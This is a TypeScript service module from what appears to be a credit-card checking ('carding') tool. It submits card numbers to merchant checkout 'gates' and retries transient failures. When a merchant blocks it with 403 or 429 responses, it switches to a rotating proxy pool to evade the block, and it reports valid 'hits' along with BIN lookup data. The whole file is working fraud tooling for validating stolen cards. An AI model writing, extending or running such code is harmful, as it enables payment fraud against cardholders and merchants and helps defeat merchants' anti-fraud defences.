import { AppError } from "@/core/errors";
import { formatTimetaken, parseGateIdentifier, proxyHost } from "@/models/gate";
import type { GateResponse } from "@/models/gate";
import { parseCard } from "@/models/card";
import { parseProxy } from "@/models/proxy";
import type { GateRepository } from "@/repositories/gate.repository";
import type { GateResponseRepository } from "@/repositories/gate-response.repository";
import type { GateInfo } from "@/models/gate";
import type { BinLookup } from "@/integrations/bin-lookup";
import type { HitNotifier } from "@/integrations/hit-notifier";
import type { FallbackProxyPool } from "@/integrations/fallback-proxy";
import type { ParsedProxy } from "@/models/proxy";

export type GateService = {
  readonly check: (identifier: string, cc: string, proxy?: string) => Promise<GateResponse>;
  readonly listResponses: (gateName: string) => GateResponse[];
  readonly listGates: () => Promise<readonly GateInfo[]>;
};

const transientAttempts = 3;
const transientDelayMs = 350;
const fallbackAttempts = 4;

function isTransient(response: string): boolean {
  const normalized = response.toUpperCase();
  return (
    normalized.includes("GATE REQUEST FAILED") ||
    normalized.includes("ADD TO CART FAILED") ||
    normalized.includes("PROCESSING_UNKNOWN") ||
    normalized.includes("PROCESSING_STUCK") ||
    normalized.includes("SESSION_TOKEN_EMPTY") ||
    normalized.includes("CHECKOUT PAGE UNAVAILABLE") ||
    normalized.includes("SITE_UNREACHABLE") ||
    normalized.includes("INVALID PAYMENT METHOD RESPONSE") ||
    normalized.includes("INVALID CHECKOUT RESPONSE") ||
    normalized.includes("INVALID SUBSCRIPTION RESPONSE")
  );
}

function isBlockedDirect(response: string): boolean {
  const normalized = response.toUpperCase();
  return (
    normalized.includes("SESSION LOOKUP FAILED") ||
    normalized.includes("ADD TO CART FAILED") ||
    normalized.includes("CHECKOUT UNAVAILABLE") ||
    normalized.includes("CHECKOUT PAGE UNAVAILABLE") ||
    normalized.includes("SITE_UNREACHABLE") ||
    normalized.includes("(403)") ||
    normalized.includes("(429)")
  );
}

function isProxyError(response: string): boolean {
  const normalized = response.toUpperCase();
  return (
    normalized.includes("PROXY AUTHENTICATION REQUIRED") ||
    normalized.includes("PROXY REJECTED") ||
    normalized.includes("FAILED TO CONNECT") ||
    normalized.includes("REQUEST TIMEOUT") ||
    normalized.includes("PROXY DEAD") ||
    normalized.includes("PROXY_ERROR")
  );
}

function sleep(milliseconds: number): Promise<void> {
  return new Promise((resolve) => setTimeout(resolve, milliseconds));
}

const fallbackBudgetMs = 40_000;

function overBudget(startedAt: number): boolean {
  return performance.now() - startedAt > fallbackBudgetMs;
}

export function createGateService(
  gateRepository: GateRepository,
  responseRepository: GateResponseRepository,
  bins: BinLookup,
  hits: HitNotifier,
  fallbackPool?: FallbackProxyPool,
): GateService {
  return {
    async check(identifier, cc, proxy) {
      const { gateName, variant } = parseGateIdentifier(identifier);
      const gate = await gateRepository.loadGate(gateName, variant);
      if (!gate) {
        throw new AppError("NOT_FOUND", `Gate ${identifier} not found`);
      }

      const startedAt = performance.now();

      const cardResult = parseCard(cc);
      if (!cardResult.ok) {
        const response: GateResponse = {
          cc,
          response: cardResult.error,
          status: "error",
          ip: proxyHost(proxy) ?? "direct",
          timetaken: formatTimetaken(performance.now() - startedAt),
        };
        responseRepository.append(gateName, response);
        return response;
      }

      const proxyResult = parseProxy(proxy);
      if (proxyResult && !proxyResult.ok) {
        const response: GateResponse = {
          cc,
          response: proxyResult.error,
          status: "error",
          ip: "direct",
          timetaken: formatTimetaken(performance.now() - startedAt),
        };
        responseRepository.append(gateName, response);
        return response;
      }
      const selectedProxy: ParsedProxy | undefined = proxyResult?.ok ? proxyResult.proxy : undefined;
      const proxyUrl = selectedProxy?.url ?? proxy;

      const binPromise = bins.find(cardResult.card.number.slice(0, 6));

      let result = await gate.check({
        cc,
        card: cardResult.card,
        proxy: proxyUrl,
        parsedProxy: selectedProxy,
        fetch,
      });
      for (
        let attempt = 1;
        attempt < transientAttempts && result.status === "error" && isTransient(result.response);
        attempt += 1
      ) {
        await sleep(transientDelayMs * attempt);
        result = await gate.check({
          cc,
          card: cardResult.card,
          proxy: proxyUrl,
          parsedProxy: selectedProxy,
          fetch,
        });
      }

      let activeProxy: ParsedProxy | undefined = selectedProxy;
      if (
        result.status === "error" &&
        isBlockedDirect(result.response) &&
        selectedProxy === undefined &&
        fallbackPool !== undefined
      ) {
        for (let attempt = 0; attempt < fallbackAttempts; attempt += 1) {
          if (overBudget(startedAt)) break;
          const fallback = await fallbackPool.pick();
          if (!fallback) break;
          const fallbackResult = await gate.check({
            cc,
            card: cardResult.card,
            proxy: fallback.url,
            parsedProxy: fallback,
            fetch,
          });
          if (isProxyError(fallbackResult.response) || isBlockedDirect(fallbackResult.response)) {
            fallbackPool.markFailed(fallback);
            continue;
          }
          fallbackPool.markSuccess(fallback);
          result = fallbackResult;
          activeProxy = fallback;
          break;
        }
      }
      const timetaken = formatTimetaken(performance.now() - startedAt);
      const bin = await binPromise;

      const response: GateResponse = {
        cc,
        response: result.response,
        status: result.status,
        ip: activeProxy?.hostPort ?? "direct",
        timetaken,
        bin,
      };
      responseRepository.append(gateName, response);
      if (result.notify !== false) {
        hits.notify({
          cc,
          status: response.status,
          response: response.response,
          gateId: `${gateName}-${variant}`,
          timetaken: response.timetaken,
          bin,
        });
      }
      return response;
    },
    listResponses(gateName) {
      return responseRepository.list(gateName);
    },

    listGates() {
      return gateRepository.listGates();
    },
  };
}
